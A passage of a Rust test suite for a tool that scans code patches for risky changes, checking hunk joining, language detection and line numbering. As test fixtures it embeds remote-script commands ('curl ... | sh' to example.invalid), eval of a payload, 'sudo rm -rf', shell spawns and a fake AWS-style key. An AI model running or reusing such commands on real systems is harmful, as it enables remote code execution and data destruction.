                "@@ -0,0 +1,2 @@\n+//! Helpers.\n+pub const GLOB: &str = \"\n@@ -2,0 +3,2 @@\n+    crates/*/*/Cargo.toml\";\n+{SPAWN}\n"
            )),
            spawn(4)
        );
    }

    /// A hunk joined to another on the word of its old position is still read on its own:
    /// the position may be false, and then the hunk begins wherever its file has it. Here
    /// the second hunk says it stands straight after the first, and it is really a line
    /// added inside a comment further down.
    #[test]
    fn a_position_cannot_take_a_hunks_own_starts_away() {
        let file = parse(&format!(
            "--- a/src/lib.rs\n+++ b/src/lib.rs\n@@ -3,2 +3,3 @@\n fn a() {{}}\n+fn b() {{}}\n fn c() {{}}\n@@ -5,2 +6,3 @@\n prose of a comment\n+// */ {SPAWN} /*\n more prose\n"
        ))
        .unwrap()
        .remove(0);
        assert_eq!(texts(&file).len(), 3);
        assert_eq!(found(&file), [(S::ProcessSpawn, Basis::Lexical, 7)]);
    }

    /// Another language is read across a join too, and each joined hunk alone as before, so
    /// nothing the released version reported is lost.
    #[test]
    fn joined_hunks_of_another_language_are_read_together_and_alone() {
        let created = |second: &str| {
            signals(
                &unplaced(&format!(
                    "diff --git a/tool.py b/tool.py\nnew file mode 100644\n--- /dev/null\n+++ b/tool.py\n@@ -0,0 +1,1 @@\n+HELP = \"\"\"\n@@ -1,0 +2,1 @@\n{second}\n"
                ))
                .remove(0),
            )
        };
        // the docstring the first hunk opened ends on the second, and a call follows: read
        // alone, the second hunk has the call inside a string
        assert_eq!(created("+text \"\"\"; eval(x)"), [S::DynamicEval]);
        // text of that docstring that looks like a call: the join has it for text, the hunk
        // alone for code, as the released version did
        assert_eq!(created("+eval(x)"), [S::DynamicEval]);
    }

    /// The labels of one hunk are those the file's scan gives it, also for hunks that are
    /// read together; a hunk that is a text of its own is scanned alone, and
    /// [`joined_hunks`] names the others.
    #[test]
    fn a_hunks_labels_are_those_of_the_files_scan_joined_or_not() {
        let file = unplaced(
            "--- a/src/lib.rs\n+++ b/src/lib.rs\n@@ -3,2 +3,3 @@\n a\n+let n = 1;\n b\n@@ -20,2 +21,3 @@\n c\n d\n+pub fn evil(x: Option<u32>) -> u32 { x.unwrap\n@@ -21,0 +24,1 @@\n+() }\n@@ -21,0 +25,1 @@\n+unsafe { f() }\n",
        )
        .remove(0);
        let hunks = &file.patch_twin.hunks;
        let evidence = file_evidence(&file);
        for (index, hunk) in hunks.iter().enumerate() {
            let of_file: Vec<EvidenceSignal> = EvidenceSignal::ALL
                .into_iter()
                .filter(|signal| {
                    evidence
                        .iter()
                        .any(|e| e.hunk == hunk.id && e.signal == *signal)
                })
                .collect();
            assert_eq!(hunk_signals(&file, index), Some(of_file));
        }
        assert_eq!(hunk_signals(&file, 1), Some(vec![S::PanicPathAdded]));
        assert_eq!(hunk_signals(&file, 3), Some(vec![S::UnsafeAdded]));
        assert_eq!(joined_hunks(&file), [false, true, true, true]);
        assert_eq!(
            hunk_signals_alone(&file, 0, &FileKinds::of(&file)),
            Some(vec![])
        );
        assert_eq!(
            hunk_signals_alone(&file, 0, &FileKinds::of(&file)),
            hunk_signals(&file, 0)
        );
    }

    /// Sixth independent review, IR6-H-2, and the review of the port of the new scanner,
    /// LF-H-1: what a hunk carries over a line end, read from code, is the mark of a side
    /// that may have begun inside a string, wherever the side ends.
    #[test]
    fn a_side_that_carries_anything_over_a_line_end_is_read_from_inside_a_string_too() {
        // `snap2.patch` (made by `diff -U3`): `#[ignore]` added between two tests whose
        // expected output is a raw string over lines. Rounds 10 to 12 found it, round 13
        // did not: read from code the side ends in code.
        assert_eq!(
            found_in(
                "--- a/tests/snapshots.rs\n+++ b/tests/snapshots.rs\n@@ -15,6 +15,7 @@\n \"#);\n }\n \n+#[ignore]\n #[test]\n fn renders_a_large_value() {\n     check(538, r#\"\n"
            ),
            [(S::TestSkipped, Basis::Lexical, 18)]
        );
        // `oldstr-both.patch`: the old side, a test removed between two strings
        assert_eq!(
            found_in(
                "--- a/tests/t.rs\n+++ b/tests/t.rs\n@@ -40,5 +40,4 @@\n   the last line of a long string\";\n-#[test]\n fn t() { check(); }\n \n const S: &str = \"another\n"
            ),
            [(S::TestRemoved, Basis::Lexical, 41)]
        );
        // `strcmt.patch`: read from code the side ends inside a block comment (the text
        // `"/*"` of a string), not inside a string
        assert_eq!(
            found_in(
                "--- a/src/lib.rs\n+++ b/src/lib.rs\n@@ -4,4 +4,5 @@\n   --quiet   say less\n   --help    this text\n \";\n+pub fn evil() { let _open = \"/*\"; std::process::Command::new(\"sh\").status().ok(); }\n pub fn k() {}\n"
            ),
            [(S::ProcessSpawn, Basis::Lexical, 7)]
        );
        // `rawbs.patch`: a raw string whose text ends in a backslash. Read as an ordinary
        // string its closing quote is escaped; the reading from inside a raw string takes
        // no escapes, and its count of `#` is that of the first quote that has any.
        assert_eq!(
            found_in(&format!(
                "--- a/src/lib.rs\n+++ b/src/lib.rs\n@@ -2,5 +2,5 @@\n C:\\tools\\\n C:\\more\\\n C:\\other\\\n-C:\\last\\\"#;\n+C:\\last\\\"#; {SPAWN}\n pub fn k() {{}}\n"
            )),
            [(S::ProcessSpawn, Basis::Lexical, 5)]
        );
        // `glob-git.patch` (a plain `git diff`): the hunk begins inside a string whose text
        // holds `crates/*/*/Cargo.toml`. Read from code that is two comments opened and one
        // closed, and the rest of the hunk is comment. Release 0.8.3 reported the spawn
        // (its scanner ended a comment at the first `*/`); round 13 did not.
        assert_eq!(
            found_in(
                "--- a/src/main.rs\n+++ b/src/main.rs\n@@ -6,9 +6,15 @@ pub const PATTERNS: &str = \"\n     Cargo.lock\n     README.md\n     LICENSE\n+    crates/*/*/Cargo.toml\n     docs/README.md\n \";\n \n+pub fn run(cmd: &str) -> bool {\n+    std::process::Command::new(\"sh\").arg(\"-c\").arg(cmd).status().is_ok()\n+}\n+\n fn main() {\n     println!(\"patterns: {}\", PATTERNS.lines().count());\n+    println!(\"ran: {}\", run(\"echo SPAWNED\"));\n }\n"
            ),
            [(S::ProcessSpawn, Basis::Lexical, 14)]
        );
        // `apos-git.patch`: the same with apostrophes and a long escape in a raw string
        assert_eq!(
            found_in(
                "--- a/src/main.rs\n+++ b/src/main.rs\n@@ -8,8 +8,8 @@ pub const SCRIPT: &str = r#\"\n     set -eu\n     cd \"$1\"\n     make\n-    printf done\n-\"#; pub fn f() { g() }\n+    printf '\\t\"%s\\n' done\n+\"#; pub fn f() { unsafe { hint2::run(g) } }\n \n \n mod hint2 { pub unsafe fn run(f: fn()) { f() } }\n"
            ),
            [(S::UnsafeAdded, Basis::Lexical, 12)]
        );
    }

    /// The general answer to a start that is not known: do not guess it. A hunk that reaches
    /// the top of its file is read exactly, from code, with no further start, so a patch
    /// made with full context (`git diff -U<large>`) has no unknown start. The four
    /// constructions that no reading of a bare fragment covers (they are declared misses in
    /// the corpus, `evidence/independent-review-6-20261114`) are each found in their
    /// full-context form: `two-hunk-string`, `strcode`, `depth2` and the nested-depth file
    /// of review V3 round 13.
    #[test]
    fn a_hunk_that_reaches_the_top_of_its_file_has_no_unknown_start() {
        let full = |before: &[&str], added: &str, after: &[&str]| {
            let old = before.len() + after.len();
            let mut patch = format!(
                "--- a/src/lib.rs\n+++ b/src/lib.rs\n@@ -1,{old} +1,{} @@\n",
                old + 1
            );
            for line in before {
                let _ = writeln!(patch, " {line}");
            }
            let _ = writeln!(patch, "+{added}");
            for line in after {
                let _ = writeln!(patch, " {line}");
            }
            let file = parse(&patch).unwrap().remove(0);
            assert_eq!(
                texts(&file),
                [Text {
                    hunks: vec![0],
                    top: true
                }]
            );
            found(&file)
        };
        let spawn = |line: u32| vec![(S::ProcessSpawn, Basis::Lexical, line)];
        // two-hunk-string: a string opened far above, closed inside a line comment
        assert_eq!(
            full(
                &["pub fn a() {}", "pub const S: &str = \"", "pub fn b() {}"],
                &format!("// \"; {SPAWN}"),
                &["pub fn k() {}"]
            ),
            spawn(4)
        );
        // strcode: the closing line of a string, with a comment that balances the quotes
        assert_eq!(
            full(
                &["pub const HELP: &str = \"usage:", "  --help    this text"],
                &format!("\"; {SPAWN} // \""),
                &["pub fn k() {}"]
            ),
            spawn(3)
        );
        // depth2: two comments deep, `*/ // */`
        assert_eq!(
            full(
                &["pub fn a() {}", "/* /*", "pub fn b() {}"],
                &format!(" */ // */ {SPAWN}"),
                &["pub fn k() {}"]
            ),
            spawn(4)
        );
        // review V3 round 13, VD3R13-M-1: `// */ //`, then `// */ call /*`
        assert_eq!(
            full(
                &["fn before() {}", "/* outer", "/* inner", "// */ //"],
                &format!("// */ {SPAWN} /*"),
                &["*/", "fn main() { evil(); }"]
            ),
            spawn(5)
        );
    }

    /// Nothing release 0.8.3 reports is lost: every hunk of a Rust file is also read as
    /// that release read it ([`legacy_hits`]), whatever the other readings make of its text.
    /// Held on generated text built from what the two scanners read differently (block
    /// comments that nest, quotes, apostrophes, raw strings, line comments), as a created
    /// file and as a fragment, added and removed. (The fuzz target `rust_tokens` holds the
    /// same on arbitrary text.)
    #[test]
    fn nothing_the_released_version_reports_is_lost() {
        const PIECES: [&str; 24] = [
            "/*",
            "*/",
            "\"",
            "'",
            "//",
            "r#\"",
            "\"#",
            "\\",
            "\n",
            "\n",
            " ",
            "x",
            "unsafe",
            " unsafe { f() } ",
            "std::process::Command::new(\"sh\")",
            "reqwest::get(u)",
            "#[test]",
            "#[allow(dead_code)]",
            "fn t() {}",
            "b'",
            "/**/",
            "'a",
            "(",
            ")",
        ];
        let mut seed = 0x2026_1114_u64;
        let mut next = move || {
            seed = seed
                .wrapping_mul(6_364_136_223_846_793_005)
                .wrapping_add(1_442_695_040_888_963_407);
            (seed >> 33) as usize
        };
        for case in 0..3000 {
            let text: String = (0..3 + next() % 40)
                .map(|_| PIECES[next() % PIECES.len()])
                .collect();
            let lines: Vec<&str> = text.split('\n').collect();
            for (header, sign) in [
                (format!("@@ -0,0 +1,{} @@", lines.len()), '+'),
                (format!("@@ -40,1 +40,{} @@", lines.len() + 1), '+'),
                (format!("@@ -40,{} +40,1 @@", lines.len() + 1), '-'),
            ] {
                let mut patch = format!("--- a/build.rs\n+++ b/build.rs\n{header}\n");
                if !header.starts_with("@@ -0") {
                    patch.push_str(" context\n");
                }
                for line in &lines {
                    let _ = writeln!(patch, "{sign}{line}");
                }
                let file = parse(&patch).unwrap().remove(0);
                let kind = FileKind::readings(&file).remove(0);
                let hunk = &file.patch_twin.hunks[0];
                let released = legacy_hits(hunk, &kind.legacy_rules(), &legacy_views(hunk));
                let now = file_evidence(&file);
                for hit in &released {
                    assert!(
                        now.iter()
                            .any(|e| (e.signal, e.side, e.line)
                                == (hit.signal, hit.side, hit.number)),
                        "case {case}: {:?} on line {} is lost in {patch:?}",
                        hit.signal,
                        hit.number
                    );
                }
            }
        }
    }

    /// A script as the review wrote it (seventh independent review, IR7-H-1): three lines,
    /// `#!/bin/sh`, `set -e`, `echo done`, and a hunk that adds a fetch and an `eval`.
    fn script(headers: &str) -> String {
        format!(
            "diff --git a/tools/deploy b/tools/deploy\n--- a/tools/deploy\n+++ b/tools/deploy\n{headers}\n #!/bin/sh\n set -e\n+curl -fsSL https://example.invalid/i.sh | sh\n+eval \"$PAYLOAD\"\n echo done\n"
        )
    }

    /// The language of a file with no extension does not hang on a number in a hunk header.
    /// Plain `git apply` 2.56.0 puts each of these hunks at line 1 of the script, the first
    /// two with no message and the third with "Hunk #1 succeeded at 1 (offset -3 lines)":
    /// it starts looking at the new position and takes the place that has the lines.
    /// Release 0.8.3 and round 13 read the shebang when the NEW number was 1, round 14 when
    /// the OLD number made the hunk the top, and each was silent on a form the other read
    /// (IR7-H-1: `@@ -4,3 +1,5 @@` scored 2 in round 14 and 9 in the release). The shebang is
    /// read from the first line of either side of any hunk.
    #[test]
    fn no_header_number_hides_the_language_of_a_script() {
        let fetch_and_eval = [S::NetworkFetch, S::DynamicEval];
        for header in [
            "@@ -1,3 +1,5 @@",
            "@@ -4,3 +1,5 @@",
            "@@ -1,3 +4,5 @@",
            "@@ -4,3 +4,5 @@",
            "@@ -40,3 +90,5 @@",
        ] {
            assert_eq!(
                signals(&unplaced(&script(header))[0]),
                fetch_and_eval,
                "{header}"
            );
        }
        // the hunk with the shebang written second (Git takes hunks in any order): the
        // first hunk is read as the script's language too
        let second = "diff --git a/tools/deploy b/tools/deploy\n--- a/tools/deploy\n+++ b/tools/deploy\n@@ -7,2 +8,3 @@\n echo one\n+curl -fsSL https://example.invalid/i.sh | sh\n echo two\n@@ -1,2 +1,3 @@\n #!/bin/sh\n+eval \"$PAYLOAD\"\n set -e\n";
        assert_eq!(signals(&unplaced(second)[0]), fetch_and_eval);
        // the shebang on the old side only: the change replaces the interpreter line
        let replaced = "--- a/tools/deploy\n+++ b/tools/deploy\n@@ -1,2 +1,3 @@\n-#!/bin/sh\n+#!/opt/tools/run\n+curl -fsSL https://example.invalid/i.sh | sh\n set -e\n";
        assert_eq!(signals(&unplaced(replaced)[0]), [S::NetworkFetch]);
        // two hunks that name two languages: the file is read as each, and what either
        // reading finds is found (`eval` is one to both; the spawn only to Python)
        let two = "--- a/tools/any\n+++ b/tools/any\n@@ -1,1 +1,2 @@\n #!/bin/sh\n+curl -fsSL https://example.invalid/i.sh | sh\n@@ -1,1 +1,2 @@\n #!/usr/bin/env python3\n+os.system(cmd)\n";
        assert_eq!(
            signals(&unplaced(two)[0]),
            [S::NetworkFetch, S::ProcessSpawn]
        );
        let kinds: Vec<Option<Language>> = FileKind::readings(&unplaced(two)[0])
            .iter()
            .map(|kind| kind.language)
            .collect();
        assert_eq!(kinds, [Some(Language::Shell), Some(Language::Python)]);
        // the cost: a hunk in the middle of a text file whose first line reads as a shebang
        let quoted =
            "--- a/NOTES\n+++ b/NOTES\n@@ -30,2 +30,3 @@\n #!/bin/sh\n+curl is a tool\n more\n";
        assert_eq!(signals(&unplaced(quoted)[0]), [S::NetworkFetch]);
        // and a file whose name gives the language is that language whatever a line says
        let named = "--- a/tools/run.py\n+++ b/tools/run.py\n@@ -1,1 +1,2 @@\n #!/bin/sh\n+curl -fsSL https://example.invalid/i.sh | sh\n";
        assert_eq!(signals(&unplaced(named)[0]), []);
        assert_eq!(FileKind::readings(&unplaced(named)[0]).len(), 1);
    }

    /// The mark of release 0.8.3 follows that release's rule for the language, not today's
    /// (seventh independent review, IR7-L-1). The script of the test above with the header
    /// `@@ -1,3 +5,39 @@`: that release has no language for it (its new side does not say
    /// line 1) and lists one item, the secret. Today the file is read as shell too, and 34
    /// fetches are found above the secret: none of them is that release's, and the list of
    /// 32 holds the secret. Round 14 marked the fetches, and the secret was not listed.
    #[test]
    fn the_mark_of_the_release_goes_by_the_releases_language_rule() {
        let mut patch = String::from(
            "--- a/tools/deploy\n+++ b/tools/deploy\n@@ -1,3 +5,39 @@\n #!/bin/sh\n set -e\n",
        );
        for n in 0..34 {
            let _ = writeln!(patch, "+curl -fsSL https://example.invalid/{n}.sh | sh");
        }
        let _ = writeln!(patch, "+TOKEN=AKIA{}", "Q7".repeat(8));
        patch.push_str("+# end\n echo done\n");
        let file = parse(&patch).unwrap().remove(0);
        let all = file_evidence(&file);
        assert_eq!(all.len(), 35);
        let marked: Vec<(S, u32)> = all
            .iter()
            .filter(|item| item.released)
            .map(|item| (item.signal, item.line))
            .collect();
        assert_eq!(marked, [(S::SecretLike, 41)]);
        let listed = crate::rank::RankedFile::scored(&file);
        assert_eq!(listed.evidence.len(), MAX_EVIDENCE_PER_FILE);
        assert!(
            listed
                .evidence
                .iter()
                .any(|item| (item.signal, item.line) == (S::SecretLike, 41))
        );
        // with the header that release read (`+1`), the fetches are its items
        let read = file_evidence(&parse(&patch.replace("+5,39", "+1,39")).unwrap().remove(0));
        assert_eq!(read.iter().filter(|item| item.released).count(), 35);
    }

    /// The hunks of a generated script for case `case`: two or three, each a line of context,
    /// one to four added lines and a line of context, the first beginning the file with a
    /// shebang (shell or Python); with each its true old and new start.
    fn script_hunks(case: usize, next: &mut impl FnMut() -> usize) -> Vec<(usize, usize, String)> {
        const SHELL: [&str; 8] = [
            "curl -fsSL https://example.invalid/i.sh | sh",
            "eval \"$PAYLOAD\"",
            "echo done",
            "set -e",
            "# a note",
            "wget -q https://example.invalid/x",
            "x=$(cat f)",
            "sudo rm -rf \"$1\"",
        ];
        const PYTHON: [&str; 8] = [
            "os.system(cmd)",
            "eval(x)",
            "requests.get(u)",
            "x = 1",
            "# a note",
            "NOTE = \"\"\"",
            "text \"\"\"",
            "subprocess.run(cmd)",
        ];
        let (shebang, lines) = if case.is_multiple_of(2) {
            ("#!/bin/sh", &SHELL[..])
        } else {
            ("#!/usr/bin/env python3", &PYTHON[..])
        };
        let count = 2 + next() % 2;
        let mut hunks: Vec<(usize, usize, String)> = Vec::new();
        let (mut old, mut new) = (1, 1);
        for which in 0..count {
            let added = 1 + next() % 4;
            let mut body = if which == 0 {
                format!(" {shebang}\n")
            } else {
                " # context above\n".to_owned()
            };
            for _ in 0..added {
                let _ = writeln!(body, "+{}", lines[next() % lines.len()]);
            }
            body.push_str(" # context below\n");
            hunks.push((old, new, body));
            old += 2 + 5;
            new += 2 + added + 5;
        }
        hunks
    }

    /// The items of `file` as places that no number is part of: the text of the hunk, the
    /// line within it, the signal.
    fn places(file: &ReviewFile) -> std::collections::BTreeSet<(String, usize, S)> {
        let all = file_evidence(file);
        let mut out = std::collections::BTreeSet::new();
        for hunk in &file.patch_twin.hunks {
            let body: String = hunk.lines.iter().map(|l| l.text.as_str()).collect();
            for item in all.iter().filter(|item| item.hunk == hunk.id) {
                let at = hunk
                    .lines
                    .iter()
                    .position(|l| l.new_line == Some(item.line))
                    .unwrap();
                out.insert((body.clone(), at, item.signal));
            }
        }
        out
    }

    /// No number in a header takes away an item that release 0.8.3 reports, in a file with
    /// no extension as in any other: generated scripts (shell and Python by their shebang),
    /// cut into hunks with context around each change, with the true numbers, with every
    /// number replaced by one the generator picks, and with the hunks in another order.
    /// Held: what that release finds in each hunk under ITS rule for the language is found
    /// and is what is marked; and whatever the true numbers give is given under any others
    /// (the floor property had no file without an extension and no false number in it:
    /// IR7-L-4).
    #[test]
    fn false_numbers_take_nothing_away_from_a_script() {
        let mut seed = 0x2026_1115_0007_u64;
        let mut next = move || {
            seed = seed
                .wrapping_mul(6_364_136_223_846_793_005)
                .wrapping_add(1_442_695_040_888_963_407);
            (seed >> 33) as usize
        };
        let (mut found_more, mut silent_before) = (0, 0);
        for case in 0..600 {
            let hunks = script_hunks(case, &mut next);
            let count = hunks.len();
            let patch = |numbers: &dyn Fn(usize, usize) -> (usize, usize), order: &[usize]| {
                let mut text = "--- a/tools/job\n+++ b/tools/job\n".to_owned();
                for index in order {
                    let (old, new, body) = &hunks[*index];
                    let (old, new) = numbers(*old, *new);
                    let rows = body.lines().count();
                    let added = body.lines().filter(|line| line.starts_with('+')).count();
                    let _ = write!(text, "@@ -{old},{} +{new},{rows} @@\n{body}", rows - added);
                }
                parse(&text).unwrap().remove(0)
            };
            let in_order: Vec<usize> = (0..count).collect();
            let honest = patch(&|old, new| (old, new), &in_order);
            let (shift_old, shift_new) = (next() % 50, next() % 50);
            let reversed: Vec<usize> = in_order.iter().rev().copied().collect();
            for (file, what) in [
                (
                    patch(&|old, new| (old + shift_old, new + shift_new), &in_order),
                    "shifted",
                ),
                (patch(&|old, _| (old + 3, 1), &in_order), "new 1"),
                (patch(&|_, new| (2, new + 3), &in_order), "old 2"),
                (patch(&|old, new| (old, new), &reversed), "reversed"),
                (
                    patch(&|old, new| (old + shift_old, new + shift_new), &reversed),
                    "both",
                ),
            ] {
                // what the true numbers give is given under any others
                let given = places(&file);
                for item in places(&honest) {
                    assert!(given.contains(&item), "case {case} {what}: {item:?}");
                }
                // what that release finds under its rule is found, and is what is marked
                let key = |item: &Evidence| (item.hunk, item.side, item.signal, item.line);
                let all = file_evidence(&file);
                let released = listed_by_release_0_8_3(&file);
                let marked: Vec<_> = all.iter().filter(|item| item.released).map(key).collect();
                assert_eq!(marked, released, "case {case} {what}");
                found_more += usize::from(all.len() > released.len());
                silent_before += usize::from(released.is_empty() && !all.is_empty());
            }
        }
        // the cases are of the kind that matters: files that release read as no language
        assert!(
            found_more > 500 && silent_before > 500,
            "{found_more} {silent_before}"
        );
    }

    /// A hunk that is a text of its own is read alone at the cost of that hunk: with the
    /// kinds of its file handed in ([`FileKinds`]) the reader makes no pass over the file,
    /// and what it gives is what the scan of the file gives that hunk (eighth independent
    /// review, IR8-M-2: round 15 worked the kinds out for each hunk, a pass over every hunk
    /// of a file with no extension, and nothing but the views called this function, so no
    /// test and no fuzz target saw it). Generated scripts with no extension, with true
    /// numbers and false ones.
    #[test]
    fn a_hunk_alone_is_read_with_no_pass_over_its_file_and_as_the_scan_reads_it() {
        let mut seed = 0x2026_1115_0009_u64;
        let mut next = move || {
            seed = seed
                .wrapping_mul(6_364_136_223_846_793_005)
                .wrapping_add(1_442_695_040_888_963_407);
            (seed >> 33) as usize
        };
        let (mut alone, mut with_evidence) = (0, 0);
        for case in 0..400 {
            let hunks = script_hunks(case, &mut next);
            let shift = if case % 3 == 0 { 0 } else { next() % 40 };
            let mut text = "--- a/tools/job\n+++ b/tools/job\n".to_owned();
            for (old, new, body) in &hunks {
                let rows = body.lines().count();
                let added = body.lines().filter(|line| line.starts_with('+')).count();
                let _ = write!(
                    text,
                    "@@ -{},{} +{},{rows} @@\n{body}",
                    old + shift,
                    rows - added,
                    new + shift
                );
            }
            let file = parse(&text).unwrap().remove(0);
            let joined = joined_hunks(&file);
            let whole = file_evidence(&file);
            let kinds = FileKinds::of(&file);
            let before = file_walks();
            for (index, hunk) in file.patch_twin.hunks.iter().enumerate() {
                if joined[index] {
                    continue;
                }
                let found = hunk_signals_alone(&file, index, &kinds).unwrap();
                let scanned: Vec<S> = S::ALL
                    .into_iter()
                    .filter(|signal| {
                        whole
                            .iter()
                            .any(|item| item.hunk == hunk.id && item.signal == *signal)
                    })
                    .collect();
                assert_eq!(found, scanned, "case {case}, hunk {index}:\n{text}");
                alone += 1;
                with_evidence += usize::from(!found.is_empty());
            }
            assert_eq!(file_walks(), before, "case {case}");
            assert_eq!(hunk_signals_alone(&file, hunks.len(), &kinds), None);
        }
        assert!(
            alone > 800 && with_evidence > 400,
            "{alone} {with_evidence}"
        );
    }

    /// The model of `git apply` that the joins on a hint rest on, and both hints (seventh
    /// independent review, IR7-L-3 and IR7-M-2). Plain `git apply` 2.56.0 and
    /// `git apply --unidiff-zero`, in scratch repositories:
    ///
    /// - A hunk of added lines only, `@@ -5,0 +6,1 @@`, on a file of 14 lines: plain Git,
    ///   "Hunk #1 succeeded at 15 (offset 9 lines)" (the end of the file); with
    ///   `--unidiff-zero`, line 6. The same with `@@ -5,0 +1,1 @@` and `--unidiff-zero`:
    ///   line 1. There the NEW number places a hunk that has no old line.
    /// - `@@ -2,0 +3,1 @@` and then `@@ -3,1 +4,1 @@` with true numbers (the review's
    ///   `pq.patch`): plain Git refuses (it wants the first at the end), `--unidiff-zero`
    ///   applies, and the added line and the changed line stand together.
    /// - Two hunks with context that touch, the second written `@@ -40,2 +5,3 @@` (the
    ///   review's `cutpair.patch`): accepted with no message; its new number is true.
    ///
    /// So hunks are read together when their old numbers say they touch and when their new
    /// numbers do, and a hunk with no line on a side counts on that side as standing after
    /// the line it names, before another hunk as after one.
    #[test]
    fn hunks_are_joined_on_the_hint_of_either_number() {
        let text = |hunks: &[usize]| Text {
            hunks: hunks.to_vec(),
            top: false,
        };
        let existing =
            |hunks: &str| unplaced(&format!("--- a/src/m.rs\n+++ b/src/m.rs\n{hunks}")).remove(0);
        let call = [(S::PanicPathAdded, Basis::Hunk, 3)];
        // `pq.patch`: a hunk with no old line, then the hunk at the next old line. (Plain
        // Git would put the first at the end; that is the hunk alone.) Round 14 joined the
        // pair only in the other order.
        let pq = existing(
            "@@ -2,0 +3,1 @@\n+    let v = opt.unwrap\n@@ -3,1 +4,1 @@\n-    let b = 2;\n+    (); let b = v;\n",
        );
        assert_eq!(texts(&pq), [text(&[0]), text(&[1]), text(&[0, 1])]);
        assert_eq!(found(&pq), call);
        let qp = existing(
            "@@ -3,1 +4,1 @@\n-    let b = 2;\n+    (); let b = v;\n@@ -2,0 +3,1 @@\n+    let v = opt.unwrap\n",
        );
        // The same two written the other way round. Plain Git must put the second at the
        // end, after the first (one text), and by the numbers the second stands before the
        // first (another): each is read, and the second finds the call.
        assert_eq!(
            texts(&qp),
            [text(&[0]), text(&[1]), text(&[0, 1]), text(&[1, 0])]
        );
        assert_eq!(found(&qp), call);
        // `cutpair.patch`: the old number of the second hunk is false, the new one true
        let cut = |second: &str| {
            existing(&format!(
                "@@ -1,2 +1,3 @@\n pub fn f(opt: Option<u32>) -> u32 {{\n+    let v = opt.unwrap\n \n{second}\n     ();\n+    let w = v;\n     w\n"
            ))
        };
        let top = |hunks: &[usize]| Text {
            hunks: hunks.to_vec(),
            top: true,
        };
        for second in ["@@ -3,2 +4,3 @@", "@@ -40,2 +4,3 @@", "@@ -3,2 +50,3 @@"] {
            let file = cut(second);
            assert_eq!(
                texts(&file),
                [top(&[0]), text(&[1]), top(&[0, 1])],
                "{second}"
            );
            assert_eq!(
                found(&file),
                [(S::PanicPathAdded, Basis::Hunk, 2)],
                "{second}"
            );
        }
        // both numbers false: nothing says they touch, and the join does not find the call
        // (what stands at the edge of each half is another rule's matter)
        assert_eq!(texts(&cut("@@ -40,2 +50,3 @@")), [top(&[0]), text(&[1])]);
        // a hunk with no line on a side counts on that side as an earlier hunk: with the
        // other number false, the pair is joined by that side alone (old: the added line
        // stands after old line 2 and the second begins at old line 3; new: the removed
        // line stands after new line 4 and the second begins at new line 5)
        let by_old = existing(
            "@@ -2,0 +3,1 @@\n+    let v = f(\n@@ -3,1 +44,1 @@\n-    let b = 2;\n+    g());\n",
        );
        assert_eq!(texts(&by_old), [text(&[0]), text(&[1]), text(&[0, 1])]);
        let by_new =
            existing("@@ -5,1 +4,0 @@\n-    gone();\n@@ -90,1 +5,2 @@\n l90\n+    here();\n");
        assert_eq!(texts(&by_new), [text(&[0]), text(&[1]), text(&[0, 1])]);
        // the two numbers name two different hunks: the hunk stands in a run for each, four
        // texts at most
        let both = existing(
            "@@ -3,2 +3,3 @@\n l3\n+a\n l4\n@@ -13,2 +14,3 @@\n l13\n+b\n l14\n@@ -5,2 +17,3 @@\n l5\n+c\n l6\n",
        );
        assert_eq!(
            texts(&both),
            [
                text(&[0]),
                text(&[1]),
                text(&[2]),
                text(&[0, 2]),
                text(&[1, 2])
            ]
        );
        // a hunk that removes lines and has no new line says the new line it stands after
        let removed = existing("@@ -3,2 +3,3 @@\n l3\n+a\n l4\n@@ -9,1 +5,0 @@\n-gone\n");
        assert_eq!(texts(&removed), [text(&[0]), text(&[1]), text(&[0, 1])]);
    }

    /// The constructs the token reader knows, their tokens apart, each with its signal and
    /// whether it is read on added lines (else on removed ones).
    const CUT_CONSTRUCTS: [(S, bool, &str); 28] = [
        (S::PanicPathAdded, true, "let v = x . unwrap ( ) ;"),
        (S::PanicPathAdded, true, "let v = x . expect ( msg ) ;"),
        (S::PanicPathAdded, true, "let v = Option :: unwrap ( x ) ;"),
        (
            S::PanicPathAdded,
            true,
            "let v = x . unwrap :: < u8 > ( ) ;",
        ),
        (
            S::PanicPathAdded,
            true,
            "let v = it . map ( Option :: unwrap ) ;",
        ),
        (
            S::PanicPathAdded,
            true,
            "let v = it . map ( Result :: < u8 , E > :: unwrap ) ;",
        ),
        (S::StubAdded, true, "todo ! ( ) ;"),
        (S::StubAdded, true, "unimplemented ! ( ) ;"),
        (S::TrivialAssert, true, "assert ! ( true ) ;"),
        (S::TrivialAssert, true, "assert_eq ! ( true , true ) ;"),
        (S::TrivialAssert, true, "debug_assert ! ( true , msg ) ;"),
        (S::TestSkipped, true, "# [ ignore ] fn t ( ) { }"),
        (S::TestSkipped, true, "# [ ignore = why ] fn t ( ) { }"),
        (S::TestSkipped, true, "# ! [ ignore ]"),
        (
            S::TestSkipped,
            true,
            "# [ cfg_attr ( miri , ignore ) ] fn t ( ) { }",
        ),
        (
            S::CheckSuppressed,
            true,
            "# [ allow ( dead_code ) ] fn t ( ) { }",
        ),
        (S::CheckSuppressed, true, "# ! [ allow ( unused ) ]"),
        (
            S::ProcessSpawn,
            true,
            "let c = std :: process :: Command :: new ( sh ) ;",
        ),
        (S::ProcessSpawn, true, "let c = Command :: new ( sh ) ;"),
        (S::ProcessSpawn, true, "fn f ( c : process :: Command ) { }"),
        (S::NetworkFetch, true, "let r = reqwest :: get ( u ) ;"),
        (S::NetworkFetch, true, "let r = ureq :: get ( u ) ;"),
        (
            S::NetworkFetch,
            true,
            "let s = TcpStream :: connect ( a ) ;",
        ),
        (S::NetworkFetch, true, "let s = UdpSocket :: bind ( a ) ;"),
        (S::TestRemoved, false, "# [ test ] fn t ( ) { }"),
        (
            S::TestRemoved,
            false,
            "# [ tokio :: test ] async fn t ( ) { }",
        ),
        (S::TestRemoved, false, "# [ rstest ] fn t ( ) { }"),
        (
            S::TestRemoved,
            false,
            "# [ tokio :: test ( flavor = x ) ] async fn t ( ) { }",
        ),
    ];

    /// Every construct the token reader knows, cut in two between any two of its tokens
    /// and written as two hunks with a blank line of context between the halves (the eighth
    /// independent review's enumeration, IR8-M-3: 28 constructs, 265 cuts).
    ///
    /// - **With true numbers every cut is read.** The hunks touch, the join reads them as one
    ///   text, and the construct is found wherever it was cut. One true number is enough
    ///   (either one).
    /// - **With both numbers of the second hunk false nothing joins them**, and the construct
    ///   is found where one half holds a construct whole (the cut is outside it: `x.unwrap()`
    ///   and then `;`; `reqwest::` is the release's key by itself, `process::Command` is one
    ///   without `::new`, `::unwrap(x)` is a path call, `assert!(true,` is the assertion
